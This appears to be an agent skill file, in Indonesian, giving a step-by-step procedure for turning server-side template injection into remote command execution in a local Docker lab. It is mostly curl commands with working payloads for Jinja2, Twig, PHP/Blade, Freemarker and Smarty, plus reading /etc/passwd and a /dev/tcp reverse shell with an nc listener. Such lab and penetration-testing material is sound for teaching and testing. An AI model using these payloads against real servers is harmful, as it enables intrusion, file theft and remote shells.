---
name: hx-poc-ssti-rce
description: 'Use when input template merender {{7*7}} jadi 49.'
version: 1.1.0
author: kurasi-hermes
license: MIT
category: security
tags: ["ssti", "template-injection", "jinja2", "twig", "rce"]
triggers: ["input template merender 7*7 jadi 49", "SSTI Jinja2", "Twig _self", "template injection server"]
dependencies: ["docker", "curl", "python3", "php:8.2-apache"]
metadata:
  hermes:
    category: security
    tags: [ssti, template-injection, jinja2, twig, rce]
    related_skills: [hx-poc-lfi-ke-rce, hx-poc-sqli-upload-rce]
---

# SSTI → RCE (server-side template injection)

Nilai yang dikendalikan penyerang masuk ke **mesin template di server** (Twig/Blade/Jinja2/Freemarker/
Smarty) dan dievaluasi sebagai ekspresi. Aritmetika `{{7*7}}` yang menjadi `49` membuktikan evaluasi;
langkah berikutnya menaikkan ke eksekusi perintah. Bedakan dari template **client-side** (Vue/Angular):
di sana `{{7*7}}` baru jadi 49 setelah JS jalan, dan tidak ada RCE server.

Kelas: CWE-1336 (Template Injection). Lingkungan: Docker lokal, tanpa dana. Acuan 2026:
GHSA-9966-43cq-4mpr (Blade unescaped, CVE-2026-142638) dan EDB-52564 (Twig, CVE-2026-4257).

## When to use

- Parameter mengubah tampilan: `?tpl=`, `?view=`, `?template=`, `?name=` pada halaman greeting/email/surat.
- Fitur "custom template", "email builder", "PDF/Invoice template", form-ganti-nama di halaman sukses.
- Respons memuat `{{ }}`, `{% %}`, `{!! !!}`, `${ }` yang tidak berubah setelah refresh.
- Perlu membuktikan injeksi sisi server, bukan sekadar XSS refleksi.

Bukan untuk: XSS refleksi biasa (tanpa evaluasi), atau `{{ }}` yang hanya diganti di browser.

## Prasyarat

- Docker + image `php:8.2-apache` (`docker images | grep php`).
- Lab `ssti-lab` (lihat `references/lab-ssti-lab.md`), port `:8882` khusus lane ini.
- `curl` dengan `-G --data-urlencode` supaya `{`, `}`, `'`, spasi tidak dirusak shell.
- Uji selalu lewat `curl`, bukan browser, agar JS tidak menyamarkan hasil.

## Prosedur

1. Rekam baseline: kirim teks biasa, simpan body utuh sebagai pembanding.
```bash
curl -s -m 10 -G --data-urlencode "tpl=halo" http://127.0.0.1:8882/ -o /tmp/ssti-base.html; grep -o '<div id="out">[^<]*' /tmp/ssti-base.html
```
2. Uji evaluasi aritmetika. `49` = SSTI, teks `{{7*7}}` = bukan evaluasi server.
```bash
curl -s -m 10 -G --data-urlencode "tpl={{7*7}}" http://127.0.0.1:8882/ | grep -o '<div id="out">[^<]*' | sed 's/.*>//'
```
3. Fingerprint mesin (WAJIB sebelum pilih payload). `{{7*'7'}}`: Jinja2 → `7777777`, Twig/PHP → `49`,
   Freemarker/Smarty → error. `{{_self}}` yang mencetak objek = Twig.
```bash
curl -s -m 10 -G --data-urlencode "tpl={{7*'7'}}{{'7'*7}}" http://127.0.0.1:8882/ | grep -o '<div id="out">[^<]*' | sed 's/.*>//'
```
4. Buktikan escape tidak berlaku untuk kurung kurawal (kontrol positif murni evaluasi). `{{ '<b>x</b>' }}`
   harus tampil `&lt;b&gt;`, sedangkan `{!! '<b>x</b>' !!}` tampil mentah.
5. Eksekusi perintah sesuai mesin. PHP/Blade eval — `system()` membuang header, `id` cukup:
```bash
curl -s -m 10 -G --data-urlencode "tpl={{ system('id') }}" http://127.0.0.1:8882/ | grep -oE 'uid=[^<]+' | head -1
curl -s -m 10 -G --data-urlencode "tpl={!! shell_exec('id;uname -a') !!}" http://127.0.0.1:8882/ | grep -oE 'uid=[^<]+|Linux [^<]+' | head -2
```
6. Twig (EDB-52564/CVE-2026-4257). `_self.env` adalah jalur universal saat filter `map` diblokir sandbox:
```bash
curl -s -m 10 -G --data-urlencode "tpl={{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}" http://127.0.0.1:8882/
curl -s -m 10 -G --data-urlencode "tpl={{['id']|map('system')|join}}" http://127.0.0.1:8882/
```
7. Jinja2 — `cycler` menembus sandbox tanpa `config`:
```bash
curl -s -m 10 -G --data-urlencode "tpl={{ cycler.__init__.__globals__.os.popen('id').read() }}" http://127.0.0.1:8882/
curl -s -m 10 -G --data-urlencode "tpl={{ config.__class__.__init__.__globals__['os'].popen('id').read() }}" http://127.0.0.1:8882/
```
8. Freemarker / Smarty:
```bash
curl -s -m 10 -G --data-urlencode 'tpl=<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}' http://127.0.0.1:8882/
curl -s -m 10 -G --data-urlencode 'tpl={php}echo shell_exec("id");{/php}' http://127.0.0.1:8882/
```
9. Naikkan dampak: baca berkas, ambil hostname/user, uji egress untuk reverse shell.
```bash
curl -s -m 10 -G --data-urlencode "tpl={{ implode(PHP_EOL, array_slice(file('/etc/passwd'),0,3)) }}" http://127.0.0.1:8882/ | grep -o 'root:[^<]*' | head -1
curl -s -m 10 -G --data-urlencode "tpl={!! shell_exec('curl -s -m3 -o /dev/null -w OK%{http_code} https://example.com') !!}" http://127.0.0.1:8882/ | grep -o 'OK[0-9]*' | head -1
```
10. Reverse shell (bila egress terbukti): `bash -c 'bash -i >& /dev/tcp/127.0.0.1/9001 0>&1'`, listener
    `nc -lvnp 9001`, sisipkan lewat `shell_exec`. Catat uid, host, dan berkas yang terbaca.
11. Simpan bukti mentah (input → keluaran → status) lalu matikan lab:
```bash
docker rm -f ssti-lab
```

## Kriteria bukti

- `{{7*7}}` menghasilkan `49` **di body dari server** (bukan hasil JS) — bukti evaluasi minimal.
- Payload eksekusi menghasilkan `uid=` (mis. `uid=33(www-data)`) dan nama host dari `uname -a`.
- Fingerprint konsisten dengan satu mesin; payload yang dipakai memang payload mesin itu.
- Dampak tambahan: minimal satu berkas terbaca (`/etc/passwd`) atau egress terbukti.
- Kontrol negatif: kurung tunggal `{ 7*7 }` dan mode non-evaluasi tetap mencetak teks apa adanya.

## Jebakan

- `49` dari `{{7*7}}` **tidak** membedakan mesin; Jinja2, Twig, dan PHP sama-sama 49. Wajib `{{7*'7'}}`
  sebelum menyimpulkan mesin — salah tebak = payload mati dan sering dituduh "false positive".
- Konteks PHP `eval('return <expr>;')` hanya menerima **ekspresi**: `{{ echo 'x'; }}` gagal, `@php … @endphp`
  atau `{{ system('id') }}` yang benar.
- `system()` hanya mengembalikan baris terakhir; untuk keluaran banyak baris pakai `shell_exec`/`passthru`.
- `@eval` membungkam error → kegagalan tampak seperti string kosong, bukan pesan. Uji satu per satu.
- `{{ }}` tanpa URL-encode rusak di shell (`{a,b}` brace expansion); selalu `-G --data-urlencode`.
- Template ter-compile di-cache: setelah ubah payload di server, `php artisan view:clear` / hapus cache.
- Sandbox Twig mematikan `|map('system')`; jangan langsung menyerah — `_self.env.registerUndefinedFilterCallback`.
- Container biasanya jalan sebagai `root`; `uid=0` sah, tapi `www-data` lebih umum di produksi.
- `{{7*7}}` yang jadi 49 **setelah** JS hidup bisa berarti Vue/Angular; matikan JS atau pakai `curl`.
- Roof: SSTI tidak otomatis RCE bila engine hanya mengizinkan subset ekspresi (mis. sandbox ketat) — lapor
  sebagai "template injection, eksekusi terbatas", jangan mengklaim RCE.
- PortSwigger menegaskan SSTI didokumentasikan pertama oleh riset mereka; payload uji `${7*7}`/`{{7*7}}` harus dievaluasi server, bukan JS browser.

## Verifikasi

- Ulangi langkah 2 tiga kali; `49` harus muncul tiga kali (stabil, bukan kebetulan cache).
- Kontrol positif escape: `{{ '<b>x</b>' }}` → `&lt;b&gt;x&lt;/b&gt;`; `{!! '<b>x</b>' !!}` → `<b>x</b>`.
- Kontrol negatif: `{ 7*7 }` tetap `{ 7*7 }`, dan `mode=rawblade` mengembalikan `{{ 7*7 }}` mentah.
- Cocokkan `uid=` dengan `docker exec -u www-data ssti-lab id`; uid harus sama dengan user Apache (33).
- Simpan ≥3 baris keluaran asli (input, keluaran, status HTTP) di `verification.md`.

## Rujukan

- `references/lab-ssti-lab.md` — build lab, kode rentan, pembersihan.
- `references/payload-ssti.md` — payload per mesin + jalur eskalasi.
- `references/dorks.md` — pencarian parameter template (≤25 baris).
- `provenance.md` — GHSA-9966-43cq-4mpr (osv.dev), EDB-52564, SHA, lisensi, perubahan.

## Sumber diperiksa

- `https://portswigger.net/web-security/server-side-template-injection` — metodologi SSTI dan pemetaan mesin template; riset pertama PortSwigger (dibuka 2026-12-21).
- `https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Template_Injection_Prevention_Cheat_Sheet.html` — pencegahan SSTI: hindari template dari input pengguna, sandbox/validasi (dibuka 2026-12-21).
